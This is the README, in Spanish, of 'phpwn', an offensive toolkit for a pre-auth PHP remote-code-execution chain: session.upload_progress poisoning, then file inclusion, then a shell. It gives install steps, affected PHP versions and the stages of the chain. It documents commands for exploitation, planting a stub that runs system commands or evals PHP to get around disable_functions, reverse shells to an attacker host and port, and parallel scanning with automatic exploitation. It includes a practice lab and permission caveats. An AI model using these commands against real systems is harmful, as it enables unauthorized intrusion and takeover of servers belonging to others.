<div align="center">
  <img src="docs/assets/banner.png" alt="phpwn — session.upload_progress → LFI → RCE" width="100%">

  **Cadena de RCE pre-auth en PHP: `session.upload_progress` → LFI → shell.**

  *Leer antes de disparar. No exagerar. Dejar el objetivo como lo encontraste.*

  ![Python](https://img.shields.io/badge/Python-3.9%2B-3776AB?style=flat-square&logo=python&logoColor=white)
  ![Dependencias](https://img.shields.io/badge/dependencias-ninguna-2ea043?style=flat-square)
  ![Enfoque](https://img.shields.io/badge/enfoque-red%20team-e84c40?style=flat-square)
  ![Licencia](https://img.shields.io/badge/licencia-MIT-a371f7?style=flat-square)
  ![Tests](https://img.shields.io/badge/tests-68%20passing-2ea043?style=flat-square)
  ![CI](https://github.com/notnomoro/phpwn/actions/workflows/ci.yml/badge.svg)

  [Instalación](docs/instalacion.md) · [Comandos](docs/comandos.md) · [Laboratorio](lab/README.md) · [Issues](https://github.com/notnomoro/phpwn/issues)

  <br>

  <img src="docs/screenshots/exploit.gif?v=5" alt="phpwn exploit: RCE confirmado con stub plantado" width="780">
</div>

---

# 🎯 ¿Qué es esto?

El toolkit de la cadena `session.upload_progress` → LFI → RCE, hecho para
no disparar a ciegas. `diagnose` comprueba primero si el objetivo tiene un
`include()` de verdad; si lo tiene, la sesión se envenena, el stub se planta
y cada comando es una sola petición.

Nada de memoria, nada de subir un `.php` que el CMS sirva como texto: el
bloque viaja en base64 dentro de la sesión y lo ejecuta el propio servidor.

*Pre-auth RCE chain for CVE-2026-109618 / CVE-2026-109619: sink discovery
first, then a poisoned session file, an `include()` and a shell.*

### En 30 segundos

| Pregunta | Respuesta corta |
|---|---|
| ¿Qué hace? | Envenena un fichero de sesión PHP y lo ejecuta vía LFI: RCE pre-auth |
| ¿Contra qué funciona? | PHP con `include()` alcanzable y `session.upload_progress` activo (Apache `mod_php` o FPM; no `php -S`) |
| ¿Cómo empiezo? | `pip install .` y `phpwn diagnose https://objetivo/` |
| ¿Y si no hay sink? | Te lo dice (`none`) con pistas, en vez de gastar peticiones |
| ¿Es legal? | Solo con permiso escrito: escribe ficheros en el objetivo |

### Versiones afectadas

| Rama de PHP | Afectada si… |
|---|---|
| ≤ 8.1 (EOL) | Siempre: no hubo parche |
| 8.2 | `< 8.2.35` |
| 8.3 | `< 8.3.36` |
| 8.4 | `< 8.4.27` |
| 8.5 | `< 8.5.12` |

La versión es solo una pista: lo que decide es el sink, y eso se comprueba
con `diagnose`, no con la cabecera de PHP.

# ✨ Características

- **Mira antes de disparar.** `diagnose` clasifica cada parámetro:
  `confirmed` si lee `/etc/passwd` (o `win.ini`), `reactive` si solo cambia
  la respuesta, `ignored` si el router lo tira.
- **Si no hay sink, lo dice.** `probe` devuelve 1 y `exploit` no gasta la
  carrera contra un front controller que nunca va a incluir nada.
- **Stub con dos ganchos.** `c` lanza comandos del sistema; `p` hace `eval`
  de PHP puro, así que `disable_functions` no cierra la puerta (`--php`).
- **Reverse shell sin salir.** `revshell` levanta el listener y prueba las
  variantes (`bash`, `nc`, `python3`, PowerShell); `listen` es el listener
  suelto, estilo netcat.
- **Todo por tu proxy.** `--proxy http://127.0.0.1:8080` enruta también la
  carrera (túnel CONNECT): Burp o ZAP lo ven todo.
- **Shell interactiva completa.** `.upload`, `.download`, `.php` y `.tty`;
  cada orden es una sola petición sobre el stub.
- **Se adapta al objetivo.** `--where query|post|cookie`, `--inject`,
  `--save-path`, ritmo propio con reintento en 429 y backoff en 5xx.

# 🛠️ Instalación

Con pip (queda el comando `phpwn` en el PATH):

```bash
git clone https://github.com/notnomoro/phpwn.git
cd phpwn
pip install .
```

Sin instalar nada, Python 3.9 o posterior:

```bash
python3 phpwn.py diagnose https://objetivo/
```

El laboratorio, con Docker:

```bash
scripts/lab-up.sh          # en Windows: scripts\lab-up.ps1
python3 phpwn.py exploit http://127.0.0.1:8181/ -c 'id'
```

Cinco servicios: cadena normal, `cleanup = Off`, sink por POST/cookie, un
router sin sink y uno endurecido con `disable_functions`. ¿Sin Docker? Vale
cualquier Apache con `mod_php` (XAMPP incluido): [Instalación](docs/instalacion.md#sin-docker).

# 🕹️ Uso

| Comando | Para qué |
|---|---|
| `diagnose` | Matriz de parámetros; dice si hay sink y qué framework hay delante |
| `probe` | Huella y veredicto en una línea, varios objetivos a la vez |
| `exploit` | Huella, descubrimiento, carrera y comando (`-c`) o PHP puro (`--php`) |
| `shell` | Shell interactiva sobre el stub |
| `revshell` | Listener incorporado y variantes de payload hasta que cae la sesión |
| `listen` | Listener suelto estilo netcat |
| `scan` | Barrido en paralelo, con `--exploit` opcional |

```bash
phpwn diagnose https://objetivo/ -v
phpwn exploit https://objetivo/ --lfi-param page -c 'id' --dry-run
phpwn exploit https://objetivo/ --php 'phpinfo();' --proxy http://127.0.0.1:8080
phpwn revshell https://objetivo/ --lhost 10.10.14.5 --lport 4444
```

<div align="center">

<img src="docs/screenshots/diagnose.gif?v=5" alt="diagnose: matriz de parámetros con un sink confirmado" width="720">
<br><sub><b>diagnose</b> · un parámetro lee ficheros, el resto se ignora</sub>

<br><br>

<img src="docs/screenshots/shell.gif?v=5" alt="shell interactiva: comandos, PHP puro, subir y bajar ficheros" width="720">
<br><sub><b>shell</b> · cada orden es una sola petición sobre el stub</sub>

</div>

Todas las opciones están en [Comandos](docs/comandos.md).

# ⚙️ Cómo funciona

1. PHP copia `PHP_SESSION_UPLOAD_PROGRESS` dentro del fichero de sesión como
   nombre de variable, sin escapar: `upload_progress_<?php ... ?>|a:5:{...}`.
2. Un `multipart` lento mantiene el fichero en disco durante la ventana.
3. El poller pide `?page=/ruta/sess_<sid>` hasta ver los marcadores del
   comando.
4. El bloque se ejecuta y la salida se recorta entre un nonce.
5. Se planta un stub con dos ganchos (`c` para comandos, `p` para eval) junto
   a las sesiones: shells, transferencias y reverse shells salen de ahí.

El detalle está en [Cómo funciona](docs/como-funciona.md).

# 🧱 Límites

- Sin `include()` no hay cadena: un front controller que ignora `?page=` sale
  `none`.
- `disable_functions` apaga la shell del sistema, pero no el `eval`: usa
  `--php`.
- `session.save_path` en Redis o con `open_basedir` fuera del árbol rompe la
  inclusión.
- `php -S` lee el cuerpo entero antes de ejecutar; la carrera no funciona ahí
  (con `cleanup = Off` sí).

La lista completa está en [Límites](docs/limites.md).

# 📚 Documentación

- [Instalación](docs/instalacion.md) — pip, sin instalar y el laboratorio
- [Comandos](docs/comandos.md) — opciones, salida JSON y códigos de salida
- [Cómo funciona](docs/como-funciona.md) — la cadena paso a paso
- [Límites](docs/limites.md) — dónde no funciona y qué hacer
- [Alcance](docs/alcance.md) — qué escribe en el objetivo; léelo primero
- [Laboratorio](lab/README.md) — los cinco servicios Docker para practicar

# ¿Por qué existe phpwn?

Cuando sale una vulnerabilidad de este tipo, el exploit original casi nunca
es accesible: o no es público, o llega roto, o viene sin explicación. Me pasó
queriendo aprender esta cadena y no había nada usable.

Así que esta vez lo escribí yo. phpwn intenta ser lo que me hubiera gustado
encontrar: una herramienta profesional, que otra gente pueda usar de verdad
y, sobre todo, entender. El laboratorio, los tests y los docs están para que
cualquiera repita el experimento y aprenda cómo funciona esto por dentro.

# Código abierto

Va bajo **MIT**. Antes de apuntarlo a un host ajeno, lee
[Alcance](docs/alcance.md): escribe ficheros en el objetivo. Qué queda y cómo
retirarlo, en [Seguridad](SECURITY.md). Si algo falla, abre un
[issue](https://github.com/notnomoro/phpwn/issues) con la salida de
`diagnose -v` y el entorno.

## Créditos

La cadena que explota phpwn —`session.upload_progress` → LFI → RCE— es la
conocida como **php2shell**: una técnica pública, anterior a este
repositorio, con varias implementaciones abiertas.

---

**MIT**. El texto está en [LICENSE](LICENSE).

<div align="center">
<sub><a href="https://notnomoro.github.io">notnomoro.github.io</a> · <a href="https://www.youtube.com/@notnomoro">YouTube</a> · <a href="https://x.com/nomorooo/">X</a></sub>
</div>
